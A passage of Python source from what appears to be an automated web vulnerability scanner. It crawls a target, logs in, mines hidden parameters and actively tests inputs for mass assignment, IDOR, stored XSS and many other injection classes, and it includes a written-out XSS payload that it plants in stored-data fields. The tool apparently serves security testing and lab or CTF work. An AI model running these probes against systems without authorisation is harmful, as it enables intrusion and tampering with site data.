        if f'"{ctrl}"' in rt:                          # echo-API — it reflects everything, not binding
            return []
        for k in inj:
            needle = f'"{k}"'
            if needle in rt and needle not in bt:
                return [WebFinding("mass_assignment", "high", b.url, k,
                        f"mass assignment: an extra field {k!r} injected into the JSON body was accepted "
                        f"and reflected in the response while a random control field was NOT — the client "
                        f"can set a property it should not control (privilege/attribute escalation).",
                        "reflected-privileged-field", 0.7, verified=False)]
        return []

    async def _bola(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """BOLA/IDOR (OWASP API1) candidate: an object-id parameter whose ADJACENT values return a
        DIFFERENT but similarly-shaped 200 object — i.e. objects are walkable by changing the id.
        Numeric ids only (low FP), pagination/sizing params excluded, login/deny walls skipped.
        Tentative (verified=False): confirming a real authorization bypass needs a second identity."""
        if ip.kind not in ("path", "query"):
            return []
        name = (ip.name or "").lower()
        if name in _NON_ID_NUMERIC:
            return []
        val = (ip.original or "").strip()
        if not (val.isdigit() and (ip.kind == "path" or _ID_PARAM.search(name))):
            return []
        if not base.status or base.status >= 400:
            return []
        bsig = _volatile_stripped_len(base.text)
        if bsig < 120:                       # too small to be a meaningful object
            return []
        n = int(val)
        neighbors = [str(n + 1)] + ([str(n - 1)] if n >= 2 else [str(n + 2)])
        for nb in neighbors:
            r = await self.client.send(ip.mutate(nb))
            if not r.status or r.status >= 400:
                continue
            rtext = r.text or ""
            if (re.search(r"sign\s?in|log\s?in|please log|authentication required|not authoriz",
                          rtext, re.IGNORECASE) and "logout" not in (base.text or "").lower()):
                continue                     # adjacent id hit a login/deny wall — access denied, not BOLA
            nsig = _volatile_stripped_len(rtext)
            if nsig < 120:
                continue
            # If ONLY numbers differ (the page just echoes the id / has counters) it is NOT a distinct
            # object — require a real content difference beyond digits, of SIMILAR shape (len within 40%).
            if re.sub(r"\d+", "", rtext) == re.sub(r"\d+", "", base.text or ""):
                continue
            if abs(nsig - bsig) <= max(200, int(0.4 * bsig)):
                return [WebFinding("idor", "medium", ip.base.url, ip.name,
                        f"object-id enumeration: changing {ip.name}={val!r} to {nb!r} returned a "
                        f"DIFFERENT but similarly-shaped 200 object (sig {bsig}->{nsig}) — potential "
                        f"IDOR/BOLA; confirm cross-account access with a second identity.",
                        "id-enumeration", 0.55, verified=False)]
        return []

    _STATIC_EXT = (".css", ".js", ".mjs", ".map", ".png", ".jpg", ".jpeg", ".gif", ".svg",
                   ".ico", ".woff", ".woff2", ".ttf", ".eot", ".webp", ".avif", ".mp4",
                   ".webm", ".pdf", ".webmanifest", "manifest.json")

    @staticmethod
    def _is_static_asset(url: str, base_resp) -> bool:
        """A static asset (css/js/image/font/manifest) has no server-side query logic; actively
        fuzzing it — especially deep-parsing a .json file's fields — yields phantom boolean-diff
        'SQLi' (manifest.json short_name/name, google-fonts /css?family=…). Detect by extension
        or by a static baseline content-type."""
        try:
            path = _url.urlsplit(url).path.lower()
        except Exception:
            path = (url or "").lower()
        if path.endswith(ActiveAuditor._STATIC_EXT):
            return True
        ct = ""
        try:
            ct = (base_resp.headers or {}).get("content-type", "").lower()
        except Exception:
            pass
        return any(s in ct for s in ("text/css", "image/", "font/", "javascript",
                                     "application/manifest", "application/font"))

    async def audit_point(self, ip: InsertionPoint) -> list[WebFinding]:
        base = await self.client.send(ip.base)
        found: list[WebFinding] = []
        # FP-GUARD: never run injection checks on a static asset (css/js/image/font/manifest.json).
        # Deep-fuzzing those produces phantom boolean-diff "SQLi" — the manifest.json field and
        # google-fonts /css?family= false positives seen on the brokencrystals run.
        if self._is_static_asset(ip.base.url, base):
            logger.debug(f"[web_audit] FP-guard: skipping active injection on static asset {ip.base.url}")
            return found
        for check in (self._sqli, self._nosql, self._xss, self._lfi, self._ssti, self._cmdi,
                      self._code_injection, self._open_redirect, self._crlf, self._ssrf_inband,
                      self._ssi, self._ldap_xpath, self._hpp, self._xml_injection, self._mail_header,
                      self._xxe, self._host_header, self._cache_poison, self._csrf, self._mass_assign,
                      self._bola, self._oast):
            try:
                found += await check(ip, base)
            except Exception as e:
                logger.debug(f"[web_audit] {check.__name__} on {ip.name} failed: {e}")
        return found

    async def audit(self, points: list[InsertionPoint]) -> list[WebFinding]:
        """Active-scan every insertion point concurrently (the client caps real concurrency)."""
        pts = points[:self.max_points]
        results = await asyncio.gather(*(self.audit_point(p) for p in pts), return_exceptions=True)
        out: list[WebFinding] = []
        seen = set()
        for r in results:
            if isinstance(r, list):
                for f in r:
                    k = (f.category, f.param, _url.urlparse(f.url).path)
                    if k not in seen:
                        seen.add(k)
                        out.append(f)
        out += await self.correlate_oast()
        return out


# ── authenticated crawl ──────────────────────────────────────────────────────
async def _establish_login(client: "HttpClient", login: dict) -> bool:
    """Log in before crawling so the audit reaches the POST-LOGIN attack surface. GETs the login
    page to pick up a CSRF/anti-forgery token, POSTs the credentials, and relies on the shared
    httpx cookie jar to carry the session into every subsequent crawl/audit request."""
    lurl = login.get("url") or login.get("login_url")
    if not lurl:
        return False
    user = str(login.get("username", login.get("user", "")))
    pw = str(login.get("password", login.get("pass", "")))
    uf = str(login.get("user_field", "username")) or "username"
    pf = str(login.get("pass_field", "password")) or "password"
    body_extra = ""
    try:
        g = await client.send(Request(method="GET", url=lurl))
        m = re.search(r'name=["\'](csrf[^"\']*|_token|authenticity_token|__RequestVerificationToken|'
                      r'csrfmiddlewaretoken)["\'][^>]*value=["\']([^"\']+)', g.text or "", re.I)
        if m:
            body_extra = "&" + _url.quote(m.group(1)) + "=" + _url.quote(m.group(2))
    except Exception:
        pass
    body = f"{_url.quote(uf)}={_url.quote(user)}&{_url.quote(pf)}={_url.quote(pw)}" + body_extra
    r = await client.send(Request(method="POST", url=lurl, content_type="form", body=body,
                                  headers={"Content-Type": "application/x-www-form-urlencoded"}))
    ok = bool(getattr(r, "chain_set_cookie", False)) or (r.status in (200, 302, 303))
    logger.info(f"[web_audit] login POST to {lurl} -> status={r.status} session={'yes' if ok else 'no'}")
    return ok


# ── second-order / stored XSS ────────────────────────────────────────────────
_STORE_SINK = re.compile(
    r"name|comment|message|body|content|text|title|subject|desc|bio|note|review|feedback|"
    r"author|nick|display|about|signature|status|post|reply|remark", re.I)


async def _detect_stored_xss(client, sm: "SiteMap", points: list,
                             max_inject: int = 8, max_pages: int = 15) -> list:
    """Second-order / stored XSS: inject a unique canary (with an executable break-out) into plausible
    stored-data sinks (form/body/query fields), then RE-FETCH the crawled pages and flag any canary
    that comes back UNESCAPED on a LATER request/page — i.e. persisted, not just echoed immediately.
    Non-destructive marker (svg/onload=confirm). Bounded + best-effort."""
    seeds = [p for p in points
             if p.kind in ("body", "query") and _STORE_SINK.search(p.name or "")][:max_inject]
    if not seeds:
        return []
    injected = {}                                  # canary -> InsertionPoint
    for p in seeds:
        canary = "zqsto" + format(abs(hash((p.name, p.base.url))) & 0xFFFFFF, "06x")
        marker = f'"><svg/onload=confirm(1)>{canary}'
        try:
            await client.send(p.mutate(marker))
            injected[canary] = p
        except Exception:
            pass
    if not injected:
        return []
    findings, seen = [], set()
    pages = [r for r in sm.requests if r.method == "GET"][:max_pages]
    for r in pages:
        try:
            resp = await client.send(Request(method="GET", url=r.url, headers=dict(r.headers)))
        except Exception:
            continue
        body = resp.text or ""
        for canary, p in injected.items():
            if canary not in body:
                continue
            # executable context? the raw '<svg/onload' survived (NOT HTML-escaped to &lt;svg)
            raw_ok = "<svg/onload=confirm(1)>" + canary in body or ("<svg/onload=" in body and canary in body)
            escaped = ("&lt;svg" in body) or ("&#x3c;svg" in body.lower())
            key = (p.name, _url.urlparse(r.url).path)
            if raw_ok and not escaped and key not in seen:
                seen.add(key)
                findings.append(WebFinding(
                    "xss", "high", r.url, p.name,
                    f"STORED / second-order XSS: a canary injected in {p.name!r} at {p.base.url} "
                    f"was reflected UNESCAPED in an executable context on {r.url} (persisted).",
                    "stored", 0.9, verified=True))
    return findings


# ── orchestrator (Layer 3) ──────────────────────────────────────────────────
async def run_web_audit(seed: str, oob=None, proxy: str = "", max_pages: int = 25,
                        max_points: int = 60, time_checks: bool = True,
                        headers: Optional[dict] = None, client: "HttpClient" = None,
                        login: Optional[dict] = None,
                        extra_requests: Optional[list] = None, crawl: bool = True) -> dict:
    """Crawl → passive audit → active audit a target and return structured findings.
    Pass `client` to inject a (mock) HttpClient for testing; otherwise a real one is created.
    Pass `login` = {url, username, password[, user_field, pass_field]} to authenticate first so the
    crawl reaches the post-login attack surface.
    Pass `extra_requests` = [{method,url,body,content_type,headers}] (e.g. OpenAPI/Swagger endpoints
    from api_discover, or XHR/fetch endpoints + SPA routes discovered by the headless render-crawl)
    to actively test API/JSON endpoints the HTML crawl can't reach.
    Pass `crawl=False` to SKIP the HTML BFS crawl (fetch only the seed) and audit just the seed +
    `extra_requests` — used for the targeted follow-up pass over render-crawl-discovered endpoints so
    the whole site isn't re-crawled a second time."""
    own_client = client is None
    if own_client:
        client = HttpClient(proxy=proxy, default_headers=headers)
        await client.__aenter__()
    findings: list[WebFinding] = []
    try:
        if login and login.get("url", login.get("login_url")):
            try:
                await _establish_login(client, login)
            except Exception as e:
                logger.debug(f"[web_audit] login failed: {e}")
        # crawl=False → fetch only the seed (max_pages=1) so a targeted follow-up pass audits just the
        # seed + extra_requests (render-crawl-discovered endpoints) without re-crawling the whole site.
        sm = await Crawler(client, max_pages=(max_pages if crawl else 1)).crawl(seed)
        # caller-injected requests (e.g. API endpoints from api_discover / an OpenAPI spec, or XHR/fetch
        # endpoints + SPA routes from the headless render-crawl) — added to the SiteMap so their
        # insertion points (incl. JSON body fields) get actively tested.
        for er in (extra_requests or []):
            try:
                rq = Request(method=(er.get("method") or "POST").upper(), url=er["url"],
                             body=er.get("body", "") or "",
                             content_type=er.get("content_type", "json"),
                             headers=er.get("headers", {}) or {})
                sm.requests.append(rq)
            except Exception:
                pass
        # HIDDEN-PARAMETER MINING (Arjun-style): discover unlinked GET params on param-less pages and
        # add them as new requests so their insertion points get actively tested. Env-gated + budgeted.
        try:
            import os as _osm
            import time as _tmine
            if _osm.getenv("WEB_AUDIT_PARAM_MINING", "true").lower() in ("true", "1", "yes"):
                _deadline = _tmine.time() + int(_osm.getenv("PARAM_MINING_BUDGET_S", "45"))
                _seen_keys = {r.key() for r in sm.requests}
                _cands = [r for r in list(sm.requests)
                          if r.method == "GET" and "?" not in (r.url or "")][:6]
                for _mr in _cands:
                    if _tmine.time() > _deadline:
                        break
                    _names = await mine_hidden_params(client, _mr, sm.responses.get(_mr.key()))
                    for _n in _names:
                        _pp = _url.urlparse(_mr.url)
                        _pairs = _url.parse_qsl(_pp.query, keep_blank_values=True) + [(_n, "1")]
                        _nr = Request(method="GET",
                                      url=_pp._replace(query=_url.urlencode(_pairs)).geturl(),
                                      headers=dict(_mr.headers))
                        if _nr.key() not in _seen_keys:
                            sm.requests.append(_nr)
                            _seen_keys.add(_nr.key())
                    if _names:
                        logger.info(f"[web_audit] param-mining found {len(_names)} hidden param(s) on "
                                    f"{_mr.url}: {_names}")
        except Exception as _pme:
            logger.debug(f"[web_audit] param-mining skipped: {_pme}")
        pa = PassiveAuditor()
        for req in sm.requests:
            resp = sm.responses.get(req.key())
            if resp is not None:
                findings += pa.analyze(req, resp)
        heavy: dict = {}     # query/body/path — the high-value points, kept per endpoint+param
        light: dict = {}     # header/cookie — test ONCE across the whole host (host-wide), not per page
        for req in sm.requests:
            for ip in enumerate_insertion_points(req):
                if ip.kind in ("query", "body", "path"):
                    k = (ip.kind, ip.name, req.key())
                    cur = heavy.get(k)
                    # prefer a valid, testable value (id=2 over id=0/empty) so boolean/quote
                    # differentials actually differ — testing an empty record finds nothing.
                    if cur is None or _value_score(ip.original) > _value_score(cur.original):
                        heavy[k] = ip
                else:
                    light.setdefault((ip.kind, ip.name), ip)
        # heavy points FIRST so the budget is spent on real params, not 150 header duplicates.
        points = list(heavy.values()) + list(light.values())
        aa = ActiveAuditor(client, oob=oob, time_checks=time_checks, max_points=max_points)
        findings += await aa.audit(points)
        # SECOND-ORDER / STORED XSS: inject a canary into stored-data sinks, then re-fetch pages and
        # flag any canary that comes back UNESCAPED on a LATER request/page (env-gated + budgeted).
        try:
            import os as _osx
            if _osx.getenv("WEB_AUDIT_STORED_XSS", "true").lower() in ("true", "1", "yes"):
                findings += await _detect_stored_xss(client, sm, points)
        except Exception as _sxe:
            logger.debug(f"[web_audit] stored-xss pass skipped: {_sxe}")
    finally:
        if own_client:
            await client.__aexit__(None, None, None)
    # dedup — collapse identical passive noise (missing headers repeat on every page)
    uniq: dict = {}
    for f in findings:
        k = (f.category, f.technique, f.param, f.evidence[:60])
        if k not in uniq or f.confidence > uniq[k].confidence:
            uniq[k] = f
    fl = sorted(uniq.values(), key=lambda f: (-f.confidence, f.category))
    pages = len({_url.urlparse(r.url).path for r in sm.requests})
    # Surface EVERY crawled same-host URL (GET) — this includes the robots.txt/sitemap seed paths
    # (e.g. a CTF's Disallow stage dir) that carry no finding of their own. Without this the engine
    # never learns those pages exist and multi-stage progression stalls. Deduped, capped.
    seed_host = _url.urlparse(seed).netloc
    discovered: list[str] = []
    _seen_disc: set = set()
    for r in sm.requests:
        if r.method != "GET":
            continue
        u = (r.url or "").split("#")[0]
        if u and u not in _seen_disc and _url.urlparse(u).netloc == seed_host:
            _seen_disc.add(u)
            discovered.append(u)
        if len(discovered) >= 200:
            break
    return {"seed": seed, "pages": pages, "insertion_points": len(points),
            "discovered": discovered, "findings": [f.to_dict() for f in fl]}


def run_web_audit_sync(seed: str, **kwargs) -> dict:
    """Blocking wrapper — runs the async audit in a dedicated thread + event loop so it works
    even when called from inside the engine's own running event loop (sync tool handler)."""
    import threading
    box: dict = {}

    def _runner():
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        try:
            box["data"] = loop.run_until_complete(run_web_audit(seed, **kwargs))
        except Exception as e:  # noqa: BLE001
            box["error"] = f"{type(e).__name__}: {e}"
        finally:
            loop.close()

    t = threading.Thread(target=_runner, daemon=True)
    t.start()
    t.join()
    if "error" in box:
        return {"seed": seed, "pages": 0, "insertion_points": 0, "findings": [], "error": box["error"]}
    return box.get("data", {"seed": seed, "pages": 0, "insertion_points": 0, "findings": []})
